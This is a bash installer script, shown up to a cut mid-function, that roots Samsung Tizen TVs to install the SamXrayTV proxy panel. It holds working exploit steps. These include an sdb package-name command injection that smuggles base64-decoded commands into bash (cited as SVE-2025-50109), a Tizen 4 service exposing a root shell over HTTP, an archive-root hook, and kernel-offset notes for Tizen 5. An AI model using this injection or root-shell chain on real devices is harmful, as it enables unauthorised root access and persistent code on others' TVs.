#!/usr/bin/env bash
# One-shot installer for a Samsung Tizen TV (developer mode + sdb).
# Detects the Tizen version first, then dispatches:
#   Tizen 4.x  -> rootprobe4 WGT service + in-memory root scan + JS ELF loader
#   Tizen 5.x  -> no public persistent root; --try-tizen5 runs the 4.x probe for diagnostics
#   Tizen 6.0+ -> sdb package-name injection + archive-root + dotnet/goloader
# Usage: scripts/install.sh <TV_IP> [--skip-build] [--no-app] [--sdb PATH] [--tizen PATH]
#                            [--tizen-profile NAME] [--try-tizen5]
#                            [--enable-sdb-proxy] [--enable-debug-shell]
# By default the installer downloads the signed SamXrayTV TV app WGT from the
# latest GitHub release and installs it on the TV. --no-app skips the download
# and leaves only the web panel/VPN runtime.
# Set PANEL_PASS in the environment to pass the panel password non-interactively;
# ROOTPROBE_TOKEN overrides the Tizen 4 root-probe token.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
BUILD_DIR="${OUT_DIR:-$ROOT/build}"
case "$BUILD_DIR" in /*) ;; *) BUILD_DIR="$ROOT/$BUILD_DIR" ;; esac
APP_DIR="/opt/usr/home/owner/share/samxraytv"
UNIT_DIR="/opt/usr/home/owner/.config/systemd/user"
STAGE_SCRIPT="/home/owner/share/tmp/sdk_tools/.samxraytv-install.sh"
TOOLS_DIR="${SAMXRAY_TOOLS_DIR:-$BUILD_DIR/tools}"
SDB_BIN="${SDB:-}"
TIZEN_BIN="${TIZEN:-}"
TIZEN_PROFILE="${TIZEN_PROFILE:-samxraytv}"
SDB_VERSION="4.2.36"
TIZEN_CLI_VERSION="6.1"
SDB_URL="https://download.tizen.org/sdk/tizenstudio/official/binary/sdb_${SDB_VERSION}_ubuntu-64.zip"
TIZEN_CLI_URL="https://download.tizen.org/sdk/Installer/tizen-studio_${TIZEN_CLI_VERSION}/web-cli_Tizen_Studio_${TIZEN_CLI_VERSION}_ubuntu-64.bin"
APP_ASSET_URL="${SAMXRAY_APP_URL:-https://github.com/ibcsz12/SamXrayTV/releases/latest/download/samxraytv-app.wgt}"
SKIP_BUILD=0
INSTALL_APP=1
TRY_TIZEN5=0
ENABLE_PROXY=0
ENABLE_DEBUG_SHELL="${ROOTPROBE_DEBUG_SHELL:-0}"
PANEL_PASS="${PANEL_PASS:-}"
PANEL_PASS_FILE="$BUILD_DIR/panel.pass"
PROBE_TOKEN="${ROOTPROBE_TOKEN:-}"
PROBE_TOKEN_FILE="$BUILD_DIR/probe.token"
TV4_API_V2=0
TV_IP=""

usage() {
  echo "usage: $0 <TV_IP> [--skip-build] [--no-app] [--sdb /path/to/sdb] [--tizen /path/to/tizen]" >&2
  echo "       [--tizen-profile NAME] [--try-tizen5] [--enable-sdb-proxy]" >&2
  echo "       [--enable-debug-shell]" >&2
  echo "env: PANEL_PASS (panel password, prompted if unset), ROOTPROBE_TOKEN (Tizen 4 token)" >&2
  exit 2
}

while [ $# -gt 0 ]; do
  case "$1" in
    --skip-build) SKIP_BUILD=1 ;;
    --no-app) INSTALL_APP=0 ;;
    --sdb) shift; SDB_BIN="${1:-}" ;;
    --tizen) shift; TIZEN_BIN="${1:-}" ;;
    --tizen-profile) shift; TIZEN_PROFILE="${1:-}" ;;
    --try-tizen5) TRY_TIZEN5=1 ;;
    --enable-sdb-proxy) ENABLE_PROXY=1 ;;
    --enable-debug-shell) ENABLE_DEBUG_SHELL=1 ;;
    -h|--help) usage ;;
    -*) usage ;;
    *) TV_IP="$1" ;;
  esac
  shift
done
[ -n "$TV_IP" ] || usage
command -v curl >/dev/null 2>&1 || { echo "curl not found" >&2; exit 1; }

resolve_sdb() {
  if [ -n "$SDB_BIN" ]; then
    if command -v "$SDB_BIN" >/dev/null 2>&1; then
      SDB_BIN="$(command -v "$SDB_BIN")"
      return 0
    fi
    [ -x "$SDB_BIN" ] && return 0
    echo "error: sdb not found: $SDB_BIN" >&2
    exit 1
  fi
  if command -v sdb >/dev/null 2>&1; then
    SDB_BIN="$(command -v sdb)"
    return 0
  fi
  if [ -x "$TOOLS_DIR/sdb" ]; then
    SDB_BIN="$TOOLS_DIR/sdb"
    return 0
  fi
  echo "==> sdb not found; downloading Tizen SDB $SDB_VERSION"
  mkdir -p "$TOOLS_DIR"
  local zip="$TOOLS_DIR/sdb_${SDB_VERSION}_ubuntu-64.zip" tmp found
  if [ ! -s "$zip" ]; then
    curl -fL --retry 3 -o "$zip.part" "$SDB_URL" || {
      echo "error: could not download $SDB_URL" >&2
      exit 1
    }
    mv "$zip.part" "$zip"
  fi
  tmp="$TOOLS_DIR/.sdb-extract"
  rm -rf "$tmp"
  mkdir -p "$tmp"
  if command -v unzip >/dev/null 2>&1; then
    unzip -oq "$zip" -d "$tmp"
  else
    python3 -m zipfile -e "$zip" "$tmp"
  fi
  found="$(find "$tmp" -type f -name sdb | head -n 1)"
  if [ -z "$found" ]; then
    echo "error: sdb binary missing in $zip" >&2
    exit 1
  fi
  install -m 0755 "$found" "$TOOLS_DIR/sdb"
  rm -rf "$tmp"
  SDB_BIN="$TOOLS_DIR/sdb"
  echo "    sdb ready: $SDB_BIN"
}

resolve_sdb
echo "==> sdb binary: $SDB_BIN"

SERIAL=""
connect_sdb() {
  local port
  for port in 26101 26102; do
    "$SDB_BIN" connect "$TV_IP:$port" >/dev/null 2>&1 || true
  done
  for port in 26101 26102; do
    if "$SDB_BIN" devices 2>/dev/null | awk -v s="$TV_IP:$port" '$1==s && $2=="device" {found=1} END{exit !found}'; then
      SERIAL="$TV_IP:$port"
      return 0
    fi
  done
  return 1
}
connect_sdb || { echo "sdb: TV $TV_IP not reachable on 26101/26102" >&2; "$SDB_BIN" devices >&2 || true; exit 1; }
echo "==> sdb $SERIAL"

# Version gate: no build, signing or push happens before this branch.
CAP="$("$SDB_BIN" -s "$SERIAL" capability 2>/dev/null || true)"
PLATFORM="$(printf '%s\n' "$CAP" | sed -n 's/^platform_version://p' | tr -d '\r' | head -n 1)"
if [ -z "$PLATFORM" ]; then
  echo "error: could not read platform_version from sdb capability" >&2
  exit 1
fi
PLATFORM_MAJOR="${PLATFORM%%.*}"
case "$PLATFORM_MAJOR" in ''|*[!0-9]*) echo "error: unexpected Tizen version '$PLATFORM'" >&2; exit 1 ;; esac
echo "==> Tizen $PLATFORM"

tv_push() {
  "$SDB_BIN" -s "$SERIAL" push "$1" "$2" >/dev/null
}

gen_secret() {
  head -c "${1:-16}" /dev/urandom | od -An -tx1 | tr -d ' \n'
}

ensure_panel_pass() {
  local p1="" p2=""
  if [ -z "$PANEL_PASS" ] && [ -t 0 ]; then
    echo "==> set the web panel password for http://$TV_IP:18080"
    while :; do
      read -r -s -p "==> panel password (empty = generate): " p1; echo >&2
      if [ -z "$p1" ]; then break; fi
      read -r -s -p "==> repeat panel password: " p2; echo >&2
      if [ "$p1" = "$p2" ]; then PANEL_PASS="$p1"; break; fi
      echo "passwords do not match" >&2
    done
  fi
  if [ -z "$PANEL_PASS" ]; then
    if [ ! -t 0 ] && [ -s "$PANEL_PASS_FILE" ]; then
      PANEL_PASS="$(cat "$PANEL_PASS_FILE")"
    else
      PANEL_PASS="$(gen_secret 8)"
      echo "==> generated panel password: $PANEL_PASS (saved in $PANEL_PASS_FILE)"
    fi
  fi
  [ -n "$PANEL_PASS" ] || { echo "error: empty panel password" >&2; exit 1; }
  mkdir -p "$BUILD_DIR"
  printf '%s' "$PANEL_PASS" > "$PANEL_PASS_FILE"
  chmod 600 "$PANEL_PASS_FILE"
}

ensure_probe_token() {
  if [ -z "$PROBE_TOKEN" ]; then
    if [ -s "$PROBE_TOKEN_FILE" ]; then
      PROBE_TOKEN="$(cat "$PROBE_TOKEN_FILE")"
    else
      PROBE_TOKEN="$(gen_secret 16)"
    fi
  fi
  [ -n "$PROBE_TOKEN" ] || { echo "error: empty root probe token" >&2; exit 1; }
  mkdir -p "$BUILD_DIR"
  printf '%s' "$PROBE_TOKEN" > "$PROBE_TOKEN_FILE"
  chmod 600 "$PROBE_TOKEN_FILE"
}

ensure_geo() {
  GEOIP="$BUILD_DIR/tv/geoip.dat"
  GEOSITE="$BUILD_DIR/tv/geosite.dat"
  if [ ! -f "$GEOIP" ]; then
    echo "    downloading geoip.dat"
    curl -fsSL -o "$GEOIP" \
      "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geoip.dat"
  fi
  if [ ! -f "$GEOSITE" ]; then
    echo "    downloading geosite.dat"
    curl -fsSL -o "$GEOSITE" \
      "https://github.com/Loyalsoldier/v2ray-rules-dat/releases/latest/download/geosite.dat"
  fi
}

tizen5_guide() {
  cat >&2 <<'EOF'
Tizen 5.x: no universal public root exists as of 2026.

What is known:
  * The Tizen 4.x WGT probe does not reach cred on Tizen 5.0: cred lives in the
    blocked 0x40000000-0x60000000 window, while /dev/sdp_mem only exposes
    0x60000000-0x80000000 (checked on UE50RU7179, T-MSLDEUC-1500.9, kernel 4.1.10).
  * Research route (fabge/musel-tizen-research): an owner-signed app reads
    /dev/sdp_mem, borrows the cred pointer of a uid-0 worker daemon
    (task_struct + 0x26c) and calls capset. uid 0 + SMACK System, volatile per
    boot, no persistence, no ready-to-run tool. A naive autoroot attempt
    panicked the kernel on that TV.
  * 2019 Muse.M only (e.g. GQ65Q70RGTXZG, T-MSMDEUC-1500.9):
    Luminger/samsung-tv-usb-root (exFAT USB exploit, AGPL-3.0).

Options:
  * Re-run with --try-tizen5 to install the same rootprobe4 WGT service and read
    /diag and /tmp/rootprobe-escalate.log on the TV. If the cred scan succeeds on
    your firmware, the installer continues; otherwise it stops with diagnostics.
  * On Muse.M use the USB exploit repos above instead.
EOF
}

resolve_tizen() {
  if [ -n "$TIZEN_BIN" ]; then
    if command -v "$TIZEN_BIN" >/dev/null 2>&1; then
      TIZEN_BIN="$(command -v "$TIZEN_BIN")"
      return 0
    fi
    [ -x "$TIZEN_BIN" ] && return 0
    echo "error: tizen CLI not found: $TIZEN_BIN" >&2
    exit 1
  fi
  if command -v tizen >/dev/null 2>&1; then
    TIZEN_BIN="$(command -v tizen)"
    return 0
  fi
  local c
  for c in "$HOME/tizen-studio/tools/ide/bin/tizen" \
           "/opt/tizen-studio/tools/ide/bin/tizen" \
           "/usr/local/tizen-studio/tools/ide/bin/tizen" \
           "${TIZEN_STUDIO_HOME:-}/tools/ide/bin/tizen" \
           "$TOOLS_DIR/tizen-studio/tools/ide/bin/tizen"; do
    if [ -n "$c" ] && [ -x "$c" ]; then
      TIZEN_BIN="$c"
      return 0
    fi
  done
  echo "==> Tizen CLI not found; downloading Tizen Studio web-cli $TIZEN_CLI_VERSION (about 270 MB)"
  mkdir -p "$TOOLS_DIR"
  local installer="$TOOLS_DIR/web-cli_Tizen_Studio_${TIZEN_CLI_VERSION}_ubuntu-64.bin"
  local dest="$TOOLS_DIR/tizen-studio"
  if [ ! -s "$installer" ]; then
    curl -fL --retry 3 -o "$installer.part" "$TIZEN_CLI_URL" || {
      echo "error: could not download $TIZEN_CLI_URL" >&2
      exit 1
    }
    mv "$installer.part" "$installer"
  fi
  chmod +x "$installer"
  if [ ! -x "$dest/tools/ide/bin/tizen" ]; then
    echo "==> installing Tizen Studio CLI into $dest"
    if ! "$installer" --accept-license "$dest" >"$TOOLS_DIR/tizen-cli-install.log" 2>&1; then
      tail -n 20 "$TOOLS_DIR/tizen-cli-install.log" >&2 || true
      echo "error: Tizen Studio CLI installation failed" >&2
      exit 1
    fi
  fi
  TIZEN_BIN="$dest/tools/ide/bin/tizen"
  if [ ! -x "$TIZEN_BIN" ]; then
    echo "error: tizen CLI missing after install: $TIZEN_BIN" >&2
    exit 1
  fi
  echo "    tizen CLI ready: $TIZEN_BIN"
}

ensure_tizen_profile() {
  local keys="$BUILD_DIR/keys" pwd_file p12 pass out gen_dir
  mkdir -p "$keys"
  pwd_file="$keys/tizen4.pwd"
  p12="$keys/tizen4-author.p12"
  if [ ! -f "$pwd_file" ]; then
    head -c 12 /dev/urandom | od -An -tx1 | tr -d ' \n' > "$pwd_file"
    chmod 600 "$pwd_file"
  fi
  pass="$(cat "$pwd_file")"
  if [ ! -f "$p12" ]; then
    echo "==> creating Tizen author certificate ($p12)"
    local cert_name="samxraytv-author-$(date +%s)"
    if ! out="$("$TIZEN_BIN" certificate -a samxraytv -f "$cert_name" -p "$pass" -c RU \
          -n SamXrayTV -e samxraytv@example.com 2>&1)"; then
      echo "$out" >&2
      echo "error: tizen certificate failed" >&2
      exit 1
    fi
    gen_dir="$(printf '%s\n' "$out" | sed -n "s/.*has been generated in '\(.*\)'.*/\1/p" | tail -n 1)"
    if [ -z "$gen_dir" ] || [ ! -f "$gen_dir/$cert_name.p12" ]; then
      echo "$out" >&2
      echo "error: $cert_name.p12 not found after tizen certificate" >&2
      exit 1
    fi
    cp "$gen_dir/$cert_name.p12" "$p12"
    chmod 600 "$p12"
  fi
  if ! "$TIZEN_BIN" security-profiles list 2>/dev/null | grep -qE "^${TIZEN_PROFILE}[[:space:]]"; then
    echo "==> adding Tizen security profile '$TIZEN_PROFILE'"
    "$TIZEN_BIN" security-profiles add -f -n "$TIZEN_PROFILE" -a "$p12" -p "$pass" >/dev/null
  fi
}

sha256_file() {
  if command -v sha256sum >/dev/null 2>&1; then
    sha256sum "$1" | awk '{print $1}'
  elif command -v shasum >/dev/null 2>&1; then
    shasum -a 256 "$1" | awk '{print $1}'
  else
    openssl dgst -sha256 "$1" | awk '{print $NF}'
  fi
}

ensure_tv_app() {
  if [ "$INSTALL_APP" -ne 1 ]; then
    echo "==> TV app: skipped (--no-app)"
    return 0
  fi
  resolve_tizen
  ensure_tizen_profile
  local app_dir="$BUILD_DIR/app"
  mkdir -p "$app_dir"
  local wgt="$app_dir/samxraytv-app.wgt"
  local downloaded=0
  if [ -n "${SAMXRAY_APP_WGT:-}" ]; then
    wgt="${SAMXRAY_APP_WGT}"
    if [ ! -s "$wgt" ]; then
      echo "error: SAMXRAY_APP_WGT not found: $wgt" >&2
      return 1
    fi
  else
    echo "==> downloading SamXrayTV TV app"
    rm -f "$wgt.part"
    if curl -fL --retry 3 -o "$wgt.part" "$APP_ASSET_URL"; then
      mv "$wgt.part" "$wgt"
      downloaded=1
    else
      rm -f "$wgt.part"
      local fallback="" c
      for c in "$app_dir/SamXrayTV.wgt" "$ROOT/release/samxraytv-app.wgt"; do
        if [ -s "$c" ]; then fallback="$c"; break; fi
      done
      if [ -z "$fallback" ]; then
        echo "error: could not download $APP_ASSET_URL (use --no-app to skip, or set SAMXRAY_APP_WGT)" >&2
        return 1
      fi
      wgt="$fallback"
      echo "    download failed; using local $wgt"
    fi
  fi
  if [ "$downloaded" -eq 1 ]; then
    local sha_file="$app_dir/samxraytv-app.wgt.sha256"
    if curl -fsSL --retry 2 -o "$sha_file" "${APP_ASSET_URL}.sha256" 2>/dev/null; then
      local want got
      want="$(awk '{print $1}' "$sha_file" | head -n 1 | tr 'A-F' 'a-f')"
      got="$(sha256_file "$wgt" | tr 'A-F' 'a-f')"
      if [ -n "$want" ] && [ "$want" != "$got" ]; then
        echo "error: SamXrayTV TV app sha256 mismatch (want $want, got $got)" >&2
        rm -f "$wgt"
        return 1
      fi
    fi
  fi
  echo "==> installing SamXrayTV TV app on $TV_IP"
  local out=""
  if out="$(cd "$(dirname "$wgt")" && "$TIZEN_BIN" install -n "$(basename "$wgt")" -s "$SERIAL" 2>&1)" && \
     printf '%s\n' "$out" | grep -q 'install completed'; then
    echo "    TV app installed: samxrayapp.app"
    return 0
  fi
  echo "    TV app install did not complete; retrying after uninstall"
  "$TIZEN_BIN" uninstall -p samxrayapp.app -s "$SERIAL" >/dev/null 2>&1 || true
  if out="$(cd "$(dirname "$wgt")" && "$TIZEN_BIN" install -n "$(basename "$wgt")" -s "$SERIAL" 2>&1)" && \
     printf '%s\n' "$out" | grep -q 'install completed'; then
    echo "    TV app installed: samxrayapp.app"
    return 0
  fi
  if [ -n "$out" ]; then printf '%s\n' "$out" >&2; fi
  echo "error: could not install SamXrayTV TV app (use --no-app to skip)" >&2
  return 1
}

wait_tizen4_root() {
  local attempts="${1:-30}" i diag
  TV4_DIAG=""
  for i in $(seq 1 "$attempts"); do
    diag="$(curl -fsS --noproxy '*' -m 3 -H "X-Rootprobe-Token: $PROBE_TOKEN" \
      "http://$TV_IP:18734/diag" 2>/dev/null || true)"
    if printf '%s\n' "$diag" | grep -q '^root=true$'; then
      if printf '%s\n' "$diag" | grep -q '^api=2$'; then TV4_API_V2=1; else TV4_API_V2=0; fi
      TV4_DIAG="$(printf '%s\n' "$diag" | head -n 3)"
      return 0
    fi
    sleep 1
  done
  TV4_API_V2=0
  return 1
}

tv4_exec() {
  local script="$1" resp
  if [ "$TV4_API_V2" -eq 1 ]; then
    if ! resp="$(curl -fsS --noproxy '*' -m 25 -H "X-Rootprobe-Token: $PROBE_TOKEN" \
        --data-urlencode "cmd=$script" "http://$TV_IP:18734/exec" 2>&1)"; then
      echo "error: /exec request failed: $resp" >&2
      return 1
    fi
  else
    if ! resp="$(curl -fsS --noproxy '*' -m 25 -H "X-Rootprobe-Token: $PROBE_TOKEN" \
        -G --data-urlencode "cmd=$script" "http://$TV_IP:18734/exec" 2>&1)"; then
      echo "error: /exec request failed: $resp" >&2
      return 1
    fi
  fi
  if ! printf '%s\n' "$resp" | head -n 1 | grep -q '^rc=0$'; then
    echo "error: TV command failed:" >&2
    printf '%s\n' "$resp" >&2
    return 1
  fi
}

install_tizen4() {
  local experimental="${1:-0}"
  local wgt_dir="$BUILD_DIR/tizen4/wgt" out diag i ok
  local stage="/home/owner/share/tmp/sdk_tools"

  command -v gzip >/dev/null 2>&1 || { echo "error: gzip not found (needed to pack geo data)" >&2; exit 1; }
  ensure_panel_pass
  if [ "$SKIP_BUILD" -eq 0 ]; then
    echo "==> building Tizen 4.0 artifacts"
    bash "$ROOT/scripts/build.sh" --tizen4
  fi
  for f in tv/samxraytv tv/elfloader.js tv/samxray-service.js tv/samxraytv.service \
           tizen4/wgt/config.xml tizen4/wgt/service/service.js; do
    [ -f "$BUILD_DIR/$f" ] || {
      echo "missing $BUILD_DIR/$f (run scripts/build.sh --tizen4 or unpack a release archive)" >&2
      exit 1
    }
  done

  ensure_geo
  gzip -cn "$GEOIP" > "$GEOIP.gz"
  gzip -cn "$GEOSITE" > "$GEOSITE.gz"

  ensure_probe_token
  printf '1' > "$BUILD_DIR/.probe.debug"
  "$SDB_BIN" -s "$SERIAL" shell "mkdir -p '$stage'" >/dev/null 2>&1 || true
  tv_push "$PANEL_PASS_FILE" "$stage/panel.pass"
  tv_push "$PROBE_TOKEN_FILE" "$stage/.probe.token"
  tv_push "$BUILD_DIR/.probe.debug" "$stage/.probe.debug"

  # Idempotent path: a running root shell means the WGT is already in place.
  diag=""
  wait_tizen4_root 6 && diag="$TV4_DIAG" || true
  if [ -n "$diag" ]; then
    echo "==> rootprobe4 already running as root (skipping install)"
  else
    resolve_tizen
    ensure_tizen_profile

    echo "==> probing existing rootprobe4.Service"
    if out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
      diag=""
      wait_tizen4_root 15 && diag="$TV4_DIAG" || true
    fi

    if [ -z "$diag" ]; then
      echo "==> packaging rootprobe4.wgt (profile: $TIZEN_PROFILE)"
      rm -f "$wgt_dir/rootprobe4.wgt" "$wgt_dir/signature1.xml" \
            "$wgt_dir/author-signature.xml" "$wgt_dir/.manifest.tmp"
      if ! out="$(cd "$wgt_dir" && "$TIZEN_BIN" package -t wgt -s "$TIZEN_PROFILE" -- "$wgt_dir" 2>&1)"; then
        echo "$out" >&2
        echo "error: tizen package failed" >&2
        exit 1
      fi
      [ -f "$wgt_dir/rootprobe4.wgt" ] || {
        echo "$out" >&2
        echo "error: rootprobe4.wgt was not produced" >&2
        exit 1
      }

      echo "==> installing rootprobe4 on $TV_IP"
      local install_out="" install_ok=0
      if install_out="$(cd "$wgt_dir" && "$TIZEN_BIN" install -n rootprobe4.wgt -s "$TV_IP:26101" 2>&1)" && \
         printf '%s\n' "$install_out" | grep -q 'install completed'; then
        install_ok=1
      fi
      if [ "$install_ok" -eq 1 ]; then
        echo "==> starting rootprobe4.Service"
        if ! out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
          echo "$out" >&2
          echo "error: tizen run failed" >&2
          exit 1
        fi
      else
        # 118012: a rootprobe4 with another signature is already installed; start it.
        echo "    install did not complete; trying existing rootprobe4.Service"
        if ! out="$("$TIZEN_BIN" run -p rootprobe4.Service -s "$TV_IP:26101" 2>&1)"; then
          [ -n "$install_out" ] && printf '%s\n' "$install_out" >&2
          echo "$out" >&2
          echo "error: rootprobe4 could not be installed or started (storage full? signing mismatch?)" >&2
          exit 1
        fi
      fi
      echo "==> waiting for root shell on :18734"
      diag=""
      wait_tizen4_root 30 && diag="$TV4_DIAG" || true
    fi

    if [ -z "$diag" ]; then
      echo "error: rootprobe4 service did not reach root=true" >&2
      diag="$(curl -fsS --noproxy '*' -m 3 -H "X-Rootprobe-Token: $PROBE_TOKEN" "http://$TV_IP:18734/diag" 2>/dev/null || true)"
      [ -n "$diag" ] && printf '%s\n' "$diag" >&2
      if [ "$experimental" -eq 1 ]; then
        echo "Tizen 5.x probe did not reach uid 0; see the research routes printed by --help/README." >&2
      fi
      exit 1
    fi
    printf '%s\n' "$diag"
  fi

  echo "==> pushing runtime files to sdk_tools"
  tv_push "$BUILD_DIR/tv/samxraytv" "$stage/samxraytv"
  tv_push "$BUILD_DIR/tv/elfloader.js" "$stage/elfloader.js"
  tv_push "$BUILD_DIR/tv/samxray-service.js" "$stage/samxray-service.js"
  tv_push "$BUILD_DIR/tv/samxraytv.service" "$stage/samxraytv.service"
  tv_push "$GEOIP.gz" "$stage/geoip.dat.gz"
  tv_push "$GEOSITE.gz" "$stage/geosite.dat.gz"

  echo "==> moving files into $APP_DIR"
  tv4_exec "mkdir -p '$APP_DIR' '$UNIT_DIR/default.target.wants' && mv -f '$stage/samxraytv' '$APP_DIR/samxraytv' && mv -f '$stage/elfloader.js' '$APP_DIR/elfloader.js' && mv -f '$stage/geoip.dat.gz' '$APP_DIR/geoip.dat.gz' && mv -f '$stage/geosite.dat.gz' '$APP_DIR/geosite.dat.gz' && mv -f '$stage/samxray-service.js' '$APP_DIR/samxray-service.js' && mv -f '$stage/samxraytv.service' '$UNIT_DIR/samxraytv.service' && mv -f '$stage/panel.pass' '$APP_DIR/panel.pass' && mv -f '$stage/.probe.token' '$APP_DIR/probe.token'"
  tv4_exec "chmod 755 '$APP_DIR/samxraytv' && chmod 600 '$APP_DIR/panel.pass' '$APP_DIR/probe.token' && chmod 644 '$APP_DIR/elfloader.js' '$APP_DIR/samxray-service.js' '$APP_DIR/geoip.dat.gz' '$APP_DIR/geosite.dat.gz' '$UNIT_DIR/samxraytv.service' && ln -sf '$UNIT_DIR/samxraytv.service' '$UNIT_DIR/default.target.wants/samxraytv.service' && chown -R 5001:100 '$UNIT_DIR'"
  tv4_exec "export XDG_RUNTIME_DIR=/run/user/5001 DBUS_SESSION_BUS_ADDRESS='kernel:path=/sys/fs/kdbus/5001-user/bus'; systemctl --user daemon-reload >/dev/null 2>&1 || true"
  # Restart the app so the freshly pushed binary (with /healthz and panel auth)
  # runs. A legacy service.js only polls /api/status and cannot talk to the
  # auth-gated binary, so bounce the user unit and let systemd start the new
  # samxray-service.js from APP_DIR.
  if [ "$TV4_API_V2" -eq 1 ]; then
    tv4_exec "test -f '$APP_DIR/app.pid' && kill \$(cat '$APP_DIR/app.pid') 2>/dev/null || true"
  else
    echo "    legacy rootprobe service detected: restarting user unit with hardened service.js"
    tv4_exec "test -f '$APP_DIR/app.pid' && kill \$(cat '$APP_DIR/app.pid') 2>/dev/null || true" || true
    # Killing the legacy node drops this /exec reply; ignore the curl error and
    # wait for systemd Restart=always to bring up the new token-gated service.js.
    tv4_exec "for p in /proc/[0-9]*; do pid=\${p#/proc/}; c=\$(tr '\\0' ' ' < \"\$p/cmdline\" 2>/dev/null); case \"\$c\" in '/usr/bin/node '*samxray-service.js*) kill -9 \"\$pid\" 2>/dev/null || true ;; esac; done" 2>/dev/null || true
    diag=""
    for i in $(seq 1 40); do
      if wait_tizen4_root 1 && [ "$TV4_API_V2" -eq 1 ]; then
        diag="$TV4_DIAG"
        break
      fi
      sleep 1
    done
    if [ -z "$diag" ]; then
      echo "error: hardened service did not come up after legacy restart" >&2
      exit 1
    fi
  fi

  echo "==> cold-boot unit installed: $UNIT_DIR/samxraytv.service"

  echo "==> waiting for web panel http://$TV_IP:18080"
  ok=0
  for i in $(seq 1 45); do
    sleep 2
    if curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/healthz" >/dev/null 2>&1; then
      ok=1
      break
    fi
  done
  if [ "$ok" -ne 1 ]; then
    echo "panel did not answer; check /tmp/rootprobe-service.log, $APP_DIR/daemon.out and $APP_DIR/app.log on the TV" >&2
    exit 1
  fi
  if [ "$ENABLE_DEBUG_SHELL" = "1" ]; then
    tv4_exec "printf '1' > '$APP_DIR/probe.debug' && chmod 600 '$APP_DIR/probe.debug' && rm -f '$stage/.probe.debug' '$stage/.probe.token'"
    echo "    root console :18734 stays enabled (token in $PROBE_TOKEN_FILE)"
  else
    tv4_exec "rm -f '$APP_DIR/probe.debug' '$stage/.probe.debug' '$stage/.probe.token'"
  fi
  echo "==> panel OK"
  ensure_tv_app
  echo "==> installed. open http://$TV_IP:18080 and sign in with the panel password."
}

install_tizen6() {
  ensure_panel_pass
  if [ "$SKIP_BUILD" -eq 0 ]; then
    bash "$ROOT/scripts/build.sh"
  fi
  for f in tv/samxraytv tv/goloader.dll aroot/pkg.tar.gz; do
    [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f (run scripts/build.sh first or unpack a release archive)" >&2; exit 1; }
  done
  bash "$ROOT/scripts/sign.sh" "$BUILD_DIR"
  for f in aroot/pkg.tar.gz.signature aroot/public.pem; do
    [ -f "$BUILD_DIR/$f" ] || { echo "missing $BUILD_DIR/$f after signing" >&2; exit 1; }
  done

  # Runs a script on the TV as the sdb user through the SDB package-name
  # injection (SVE-2025-50109 foothold used by samsung-tv-root).
  tv_sh() {
    local tmp="$BUILD_DIR/.tv_step.sh"
    printf '%s\n' "$1" > "$tmp"
    tv_push "$tmp" "$STAGE_SCRIPT"
    local cmd=". $STAGE_SCRIPT"
    local b64
    b64="$(printf '%s' "$cmd" | base64 | tr -d '\n')"
    local arg="0 appinstall tpk new2.tpk\`printf\${IFS}%s\${IFS}${b64}|base64\${IFS}-d|bash\`.tpk"
    "$SDB_BIN" -s "$SERIAL" shell "$arg" >/dev/null 2>&1 || true
    sleep 3
  }

  echo "==> preparing TV directories"
  tv_sh "mkdir -p '$APP_DIR' '$APP_DIR/aroot' '$UNIT_DIR/default.target.wants' /home/owner/share/tmp/sdk_tools"

  echo "==> pushing runtime files"
  for f in samxraytv goloader.dll goloader.runtimeconfig.json \
           samxraytv-boot.dll samxraytv-boot.runtimeconfig.json \
           ads_hosts watchdog.sh; do
    tv_push "$BUILD_DIR/tv/$f" "$APP_DIR/$f"
  done
  if [ "$ENABLE_PROXY" -eq 1 ]; then
    for f in samxraytv-proxy.dll samxraytv-proxy.runtimeconfig.json; do
      tv_push "$BUILD_DIR/tv/$f" "$APP_DIR/$f"
    done
  fi
  tv_push "$PANEL_PASS_FILE" "$APP_DIR/panel.pass"

  for f in private.pem pkg.tar.gz pkg.tar.gz.signature public.pem passwd \
           SamsungTvArchiveRoot.dll SamsungTvArchiveRoot.runtimeconfig.json sdb_launch.sh; do
    [ -f "$BUILD_DIR/aroot/$f" ] || continue
    case "$f" in private.pem) continue ;; esac
    tv_push "$BUILD_DIR/aroot/$f" "$APP_DIR/aroot/$f"
  done

  echo "==> geo assets"
  ensure_geo
  tv_push "$GEOIP" "$APP_DIR/geoip.dat"
  tv_push "$GEOSITE" "$APP_DIR/geosite.dat"

  echo "==> systemd user units"
  cat > "$BUILD_DIR/samxraytv-boot.service" <<EOF
[Unit]
Description=SamXrayTV boot hook
After=basic.target

[Service]
Type=oneshot
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-boot.dll $TV_IP

[Install]
WantedBy=default.target
EOF
  tv_push "$BUILD_DIR/samxraytv-boot.service" "$UNIT_DIR/samxraytv-boot.service"
  tv_sh "chmod 755 '$APP_DIR/samxraytv' '$APP_DIR/watchdog.sh' '$APP_DIR/aroot/sdb_launch.sh' && chmod 600 '$APP_DIR/panel.pass' && chmod 644 '$UNIT_DIR/samxraytv-boot.service' && ln -sf '$UNIT_DIR/samxraytv-boot.service' '$UNIT_DIR/default.target.wants/samxraytv-boot.service'"
  if [ "$ENABLE_PROXY" -eq 1 ]; then
    cat > "$BUILD_DIR/samxraytv-proxy.service" <<EOF
[Unit]
Description=SamXrayTV SDB proxy 26102 to 26101
After=samxraytv-boot.service

[Service]
Type=simple
ExecStart=/usr/bin/dotnet $APP_DIR/samxraytv-proxy.dll $TV_IP
Restart=always
RestartSec=1

[Install]
WantedBy=default.target
EOF
    tv_push "$BUILD_DIR/samxraytv-proxy.service" "$UNIT_DIR/samxraytv-proxy.service"
    tv_sh "chmod 644 '$UNIT_DIR/samxraytv-proxy.service' && ln -sf '$UNIT_DIR/samxraytv-proxy.service' '$UNIT_DIR/default.target.wants/samxraytv-proxy.service'"
  fi

  echo "==> starting root hook (archive-root package)"
  tv_sh ". '$APP_DIR/aroot/sdb_launch.sh'"

  echo "==> waiting for web panel http://$TV_IP:18080"
  local ok=0
  for _ in $(seq 1 30); do
    sleep 2
    if curl -fsS --noproxy '*' -m 4 "http://$TV_IP:18080/healthz" >/dev/null 2>&1; then
      ok=1
      break
    fi
  done
  if [ "$ok" -ne 1 ]; then
